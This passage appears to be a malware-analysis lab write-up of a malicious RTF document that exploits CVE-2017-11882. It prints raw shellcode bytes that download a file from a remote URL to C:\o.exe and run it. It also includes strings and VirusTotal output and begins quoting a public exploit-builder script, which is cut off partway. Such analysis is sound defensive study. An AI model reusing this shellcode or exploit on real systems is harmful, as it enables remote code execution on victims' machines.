f\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x01\x00\x00\x02\x08\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01\x00\xfe\xff\x03\n\x00\x00\xff\xff\xff\xff\x02\xce\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00F\x17\x00\x00\x00Microsoft Equation 3.0\x00\x0c\x00\x00\x00DS Equation\x00\x0b\x00\x00\x00Equation.3\x00\xf49\xb2q\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x03\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'
b'\x1c\x00\x00\x00\x02\x00\xa8\xc3\x99\x02\x00\x00\x00\x00\x00\x00H\x90]\x00l\x9c[\x00\x00\x00\x00\x00\x03\x01\x01\x03\n\n\x01\x08ZZ\xb8D\xebq\x12\xbaxV4\x121\xd0\x8b\x08\x8b\t\x8b\tf\x83\xc1<\xff\xe1\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x14!@\x00\x00\x00\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x903\xc9d\x8bA0\x8b@\x0c\x8bp\x14\xad\x96\xad\x8bX\x10\x8bS<\x03\xd3\x8bRx\x03\xd3\x8br \x03\xf33\xc9A\xad\x03\xc3\x818GetPu\xf4\x81x\x04rocAu\xeb\x81x\x08ddreu\xe2\x8br$\x03\xf3f\x8b\x0cNI\x8br\x1c\x03\xf3\x8b\x14\x8e\x03\xd33\xc9Qh.exehC:\\oSRQharyAhLibrhLoadTS\xff\xd2\x83\xc4\x0cYPQf\xb9E\x00q\x00u\x00a\x00t\x00i\x00o\x00n\x00 \x00N\x00a\x00t\x00i\x00v\x00e\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00 \x00\x02\x00\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x04\x00\x00\x00\xb5\x02\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00llQhon.dhurlmT\xff\xd0\x83\xc4\x10\x8bT$\x043\xc9Qf\xb9eAQ3\xc9hoFilhoadThownlhURLDTP\xff\xd23\xc9\x8dT$$QQR\xebGQ\xff\xd0\x83\xc4\x1c3\xc9Z[SRQhxeca\x88L$\x03hWinETS\xff\xd2j\x05\x8dL$\x18Q\xff\xd0\x83\xc4\x0cZ[hessa\x83l$\x03ahProchExitTS\xff\xd2\xff\xd0\xe8\xb4\xff\xff\xffhttps://raw.githubusercontent.com/accidentalrebel/accidentalrebel.com/gh-pages/theme/images/test.png\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'
b'\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01\x05\x00\x00\x00\x00\x00\x00'
b'\x01\x00\t\x00\x00\x03\x9e\x00\x00\x00\x02\x00\x1c\x00\x00\x00\x00\x00\x05\x00\x00\x00\t\x02\x00\x00\x00\x00\x05\x00\x00\x00\x02\x01\x01\x00\x00\x00\x05'
b'\x00\x00\x00\x01\x02\xff\xff\xff\x00\x05\x00\x00\x00.\x01\x18\x00\x00\x00\x05\x00\x00\x00\x0b\x02\x00\x00\x00\x00\x05\x00\x00\x00\x0c\x02\xa0\x01`\x02'
b'\x12\x00\x00\x00&\x06\x0f\x00\x1a\x00\xff\xff\xff\xff\x00\x00\x10\x00\x00\x00\xc0\xff\xff\xff\xc6\xff\xff\xff \x02\x00\x00f\x01\x00\x00\x0b\x00\x00'
b'\x00&\x06\x0f\x00\x0c\x00MathType\x00\x00 \x00\x1c\x00\x00\x00\xfb\x02\x80\xfe\x00\x00\x00\x00\x00\x00\x90\x01\x00\x00\x00\x00'
b'\x04\x02\x00\x10Times New Roman\x00\xfe\xff\xff\xff_-\ne\x00\x00\n\x00\x00\x00\x00\x00\x04\x00\x00'
b'\x00-\x01\x00\x00\t\x00\x00\x002\n`\x01\x10\x00\x03\x00\x00\x00111\x00\n\x00\x00\x00&\x06\x0f\x00\n\x00\xff\xff\xff\xff\x01\x00'
b'\x00\x00\x00\x00\x1c\x00\x00\x00\xfb\x02\x10\x00\x07\x00\x00\x00\x00\x00\xbc\x02\x00\x00\x00\x00\x01\x02\x02"System\x00\x00H\x00\x8a'
b'\x01\x00\x00\n\x00\x06\x00\x00\x00H\x00\x8a\x01\xff\xff\xff\xffl\xe2\x18\x00\x04\x00\x00\x00-\x01\x01\x00\x04\x00\x00\x00\xf0\x01\x00\x00\x03\x00'
b'\x00\x00\x00\x00'
b'\x1c\x00\x00\x00\x02\x00\xa8\xc3\x99\x02\x00\x00\x00\x00\x00\x00H\x90]\x00l\x9c[\x00\x00\x00\x00\x00\x03\x01\x01\x03\n\n\x01\x08ZZ\xb8D\xebq\x12\xbaxV4\x121\xd0\x8b\x08\x8b\t\x8b\tf\x83\xc1<\xff\xe1\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x14!@\x00\x00\x00\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x903\xc9d\x8bA0\x8b@\x0c\x8bp\x14\xad\x96\xad\x8bX\x10\x8bS<\x03\xd3\x8bRx\x03\xd3\x8br \x03\xf33\xc9A\xad\x03\xc3\x818GetPu\xf4\x81x\x04rocAu\xeb\x81x\x08ddreu\xe2\x8br$\x03\xf3f\x8b\x0cNI\x8br\x1c\x03\xf3\x8b\x14\x8e\x03\xd33\xc9Qh.exehC:\\oSRQharyAhLibrhLoadTS\xff\xd2\x83\xc4\x0cYPQf\xb9E\x00q\x00u\x00a\x00t\x00i\x00o\x00n\x00 \x00N\x00a\x00t\x00i\x00v\x00e\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00 \x00\x02\x00\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x04\x00\x00\x00\xb5\x02\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00llQhon.dhurlmT\xff\xd0\x83\xc4\x10\x8bT$\x043\xc9Qf\xb9eAQ3\xc9hoFilhoadThownlhURLDTP\xff\xd23\xc9\x8dT$$QQR\xebGQ\xff\xd0\x83\xc4\x1c3\xc9Z[SRQhxeca\x88L$\x03hWinETS\xff\xd2j\x05\x8dL$\x18Q\xff\xd0\x83\xc4\x0cZ[hessa\x83l$\x03ahProchExitTS\xff\xd2\xff\xd0\xe8\xb4\xff\xff\xffhttps://raw.githubusercontent.com/accidentalrebel/accidentalrebel.com/gh-pages/theme/images/test.png\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'
b'\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01\x05\x00\x00\x00\x00\x00\x00'
b'\x01\x00\t\x00\x00\x03\x9e\x00\x00\x00\x02\x00\x1c\x00\x00\x00\x00\x00\x05\x00\x00\x00\t\x02\x00\x00\x00\x00\x05\x00\x00\x00\x02\x01\x01\x00\x00\x00\x05'
b'\x00\x00\x00\x01\x02\xff\xff\xff\x00\x05\x00\x00\x00.\x01\x18\x00\x00\x00\x05\x00\x00\x00\x0b\x02\x00\x00\x00\x00\x05\x00\x00\x00\x0c\x02\xa0\x01`\x02'
b'\x12\x00\x00\x00&\x06\x0f\x00\x1a\x00\xff\xff\xff\xff\x00\x00\x10\x00\x00\x00\xc0\xff\xff\xff\xc6\xff\xff\xff \x02\x00\x00f\x01\x00\x00\x0b\x00\x00'
b'\x00&\x06\x0f\x00\x0c\x00MathType\x00\x00 \x00\x1c\x00\x00\x00\xfb\x02\x80\xfe\x00\x00\x00\x00\x00\x00\x90\x01\x00\x00\x00\x00'
b'\x04\x02\x00\x10Times New Roman\x00\xfe\xff\xff\xff_-\ne\x00\x00\n\x00\x00\x00\x00\x00\x04\x00\x00'
b'\x00-\x01\x00\x00\t\x00\x00\x002\n`\x01\x10\x00\x03\x00\x00\x00111\x00\n\x00\x00\x00&\x06\x0f\x00\n\x00\xff\xff\xff\xff\x01\x00'
b'\x00\x00\x00\x00\x1c\x00\x00\x00\xfb\x02\x10\x00\x07\x00\x00\x00\x00\x00\xbc\x02\x00\x00\x00\x00\x01\x02\x02"System\x00\x00H\x00\x8a'
b'\x01\x00\x00\n\x00\x06\x00\x00\x00H\x00\x8a\x01\xff\xff\xff\xffl\xe2\x18\x00\x04\x00\x00\x00-\x01\x01\x00\x04\x00\x00\x00\xf0\x01\x00\x00\x03\x00'
b'\x00\x00\x00\x00'
b'\x01\x00\t\x00\x00\x03\x9e\x00\x00\x00\x02\x00\x1c\x00\x00\x00\x00\x00\x05\x00\x00\x00\t\x02\x00\x00\x00\x00\x05\x00\x00\x00\x02\x01\x01\x00\x00\x00\x05'
b'\x00\x00\x00\x01\x02\xff\xff\xff\x00\x05\x00\x00\x00.\x01\x18\x00\x00\x00\x05\x00\x00\x00\x0b\x02\x00\x00\x00\x00\x05\x00\x00\x00\x0c\x02\xa0\x01`\x02'
b'\x12\x00\x00\x00&\x06\x0f\x00\x1a\x00\xff\xff\xff\xff\x00\x00\x10\x00\x00\x00\xc0\xff\xff\xff\xc6\xff\xff\xff \x02\x00\x00f\x01\x00\x00\x0b\x00\x00'
b'\x00&\x06\x0f\x00\x0c\x00MathType\x00\x00 \x00\x1c\x00\x00\x00\xfb\x02\x80\xfe\x00\x00\x00\x00\x00\x00\x90\x01\x00\x00\x00\x00'
b'\x04\x02\x00\x10Times New Roman\x00\xfe\xff\xff\xff_-\ne\x00\x00\n\x00\x00\x00\x00\x00\x04\x00\x00'
b'\x00-\x01\x00\x00\t\x00\x00\x002\n`\x01\x10\x00\x03\x00\x00\x00111\x00\n\x00\x00\x00&\x06\x0f\x00\n\x00\xff\xff\xff\xff\x01\x00'
b'\x00\x00\x00\x00\x1c\x00\x00\x00\xfb\x02\x10\x00\x07\x00\x00\x00\x00\x00\xbc\x02\x00\x00\x00\x00\x01\x02\x02"System\x00\x00H\x00\x8a'
b'\x01\x00\x00\n\x00\x06\x00\x00\x00H\x00\x8a\x01\xff\xff\xff\xffl\xe2\x18\x00\x04\x00\x00\x00-\x01\x01\x00\x04\x00\x00\x00\xf0\x01\x00\x00\x03\x00'
b'\x00\x00\x00\x00'
>>> for b in findall(r"\s[0-9a-fA-F]{6,}", a):
...     b = bytes.fromhex(b.strip()) if len(b) % 2 == 1 else bytes.fromhex(b.strip() + "0")
...     c.write(b)
... 
2339
1205
83
39
39
39
39
39
39
39
39
4
2339
1205
83
39
39
39
39
39
39
39
39
4
1205
83
39
39
39
39
39
39
39
39
4
39
39
39
39
39
39
39
39
4
>>> c.close()
>>> exit()
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ strings -9 temp.bin
Equation.3
Microsoft Equation 3.0
DS Equation
Equation.3
Qh.exehC:\oSRQharyAhLibrhLoadTS
llQhon.dhurlmT
hoFilhoadThownlhURLDTP
Z[SRQhxeca
ahProchExitTS
https://raw.githubusercontent.com/accidentalrebel/accidentalrebel.com/gh-pages/theme/images/test.png
Times New Roman
Equation.3
Microsoft Equation 3.0
DS Equation
Equation.3
Qh.exehC:\oSRQharyAhLibrhLoadTS
llQhon.dhurlmT
hoFilhoadThownlhURLDTP
Z[SRQhxeca
ahProchExitTS
https://raw.githubusercontent.com/accidentalrebel/accidentalrebel.com/gh-pages/theme/images/test.png
Times New Roman
Qh.exehC:\oSRQharyAhLibrhLoadTS
llQhon.dhurlmT
hoFilhoadThownlhURLDTP
Z[SRQhxeca
ahProchExitTS
https://raw.githubusercontent.com/accidentalrebel/accidentalrebel.com/gh-pages/theme/images/test.png
Times New Roman
Times New Roman
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ 
```

We have probably a shellcode because the third part contains 3 instructions `push` to have `WinExeca\x00` in stack and other `push` for `Exit`, `Proc` and `ttps` (probably for *HTTPS*).

In hex reader we can see strings like `eAQ3.hoFilhoadThownlhURLDTP` for `URLDownloadToFileA` (`h` is probably the `push` instruction) and `hon.dhurlm` for `urlmon`. We can see multiple `90` (`nop` instructions) generally used with shellcode to start on a range of offset and execute correctly the shellcode, we can see a *path*: `hC:\oSRQharyAhLibrhLoad`, and an *extension*: `h.exe`, so probably: `C:\oaryALibrLoad` and we have a UTF-16 string: `E.q.u.a.t.i.o.n. .N.a.t.i.v.e.`. We have other potentially intesting string: `GetPu..x.rocAu..x.ddre`, probably for `GetProcAddress`. So we have the offset now: `0x00000961`.

 - https://en.wikipedia.org/wiki/List_of_file_signatures
     - `d0 cf 11 e0`: doc, xls, ppt, msi, msg
 - https://www.virustotal.com/gui/file/8f7f608a4104f2e9952f0bde07bb17187758fea0d0c53ded45cd537758c045a9
     - 43 / 60
     - `rtf`, `ole-embedded`, `cve-2017-11882`, `exploit`, `cve-2018-0802`, `cve-2017-0199`
     - BitDefender: `Exploit.CVE-2017-11882`
     - First Submission: `2021-04-02 18:12:29 UTC`
     - Network Communication:
         - GET https://raw.githubusercontent.com:443/accidentalrebel/accidentalrebel.com/gh-pages/theme/images/test.png 200
     - Processes Tree
         - 2896 - %CONHOST% "-301472849-480628-708104355-3106463871130234024-790129629-18073108861896872819
         - 816 - wmiadap.exe /F /T /R
         - 1260 - %windir%\system32\wbem\wmiprvse.exe
         - 2912 - "%CommonProgramFiles(x86)%\Microsoft Shared\EQUATION\EQNEDT32.EXE" -Embedding
         - 2832 - %windir%\system32\DllHost.exe /Processid:{3EB3C877-1F16-487C-9050-104DBCD66683}
         - 2788 - "%CommonProgramFiles(x86)%\Microsoft Shared\EQUATION\EQNEDT32.EXE" -Embedding
             - 2880 - C:\o.exe
         - 2672 - "%ProgramFiles(x86)%\Microsoft Office\Office14\WINWORD.EXE" %SAMPLEPATH%
         - 1980 - C:\Program Files (x86)\Microsoft Office\Office14\WINWORD.EXE
         - 1168 - C:\Program Files (x86)\Common Files\Microsoft Shared\EQUATION\EQNEDT32.EXE
         - 2284 - C:\Program Files (x86)\Common Files\Microsoft Shared\EQUATION\EQNEDT32.EXE
         - 912 - C:\Windows\splwow64.exe
 - https://support.microsoft.com/en-us/topic/description-of-the-security-update-for-2007-microsoft-office-suite-november-28-2017-7f275c8d-14df-8be5-3f9c-b3761bf9681d
     - eqnedt322007-kb4011604-fullfile-x86-ar-sa.exe, 4910CCE6574B83A7048EA03AAE364F5AAA6EA26D, 229A4700E68881FBA125CBF888621F006E349262AA9FD88DD78F4369790C63EB
 - https://nvd.nist.gov/vuln/detail/CVE-2017-11882
     - https://github.com/0x09AL/CVE-2017-11882-metasploit  Exploit  Third Party Advisory 
     - https://github.com/embedi/CVE-2017-11882    Exploit  Third Party Advisory 
     - https://github.com/rxwx/CVE-2017-11882  Exploit  Third Party Advisory 
     - https://github.com/unamer/CVE-2017-11882    Exploit  Third Party Advisory


https://raw.githubusercontent.com/rip1s/CVE-2017-11882/refs/heads/master/CVE-2017-11882.py

```python
#!/usr/bin/env python
# Original poc :https://github.com/embedi/CVE-2017-11882
# This version accepts a command with 17967 bytes long in maximum.
# Sorry I don't know how to read the struct in objdata, hence I cannot modify the length parameter to aquire a arbitrary length code execution.
# But that's enough for exploitation. I bet your shellcode is shorter.:)

__author__ = "@unamer"

import argparse
from struct import pack

head17k = r'''{\rtf1\ansi\ansicpg1252\deff0\nouicompat\deflang1033{\fonttbl{\f0\fnil\fcharset0 Calibri;}}
{\*\generator Riched20 6.3.9600}\viewkind4\uc1
\pard\sa200\sl276\slmult1\f0\fs22\lang9{\object\objemb\objupdate{\*\objclass Equation.3}\objw380\objh260{\*\objdata 01050000020000000B0000004571756174696F6E2E3300000000000000000000540000D0CF11E0A1B11AE1000000000000000000000000000000003E000300FEFF0900060000000000000000000000010000000100000000000000001000000200000001000000FEFFFFFF0000000000000000FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFDFFFFFF04000000FEFFFFFFFEFFFFFFFEFFFFFF060000000700000008000000090000000A0000000B0000000C0000000D0000000E0000000F000000100000001100000012000000130000001400000015000000160000001700000018000000190000001A0000001B0000001C0000001D0000001E0000001F000000200000002100000022000000230000002400000025000000260000002700000028000000FEFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF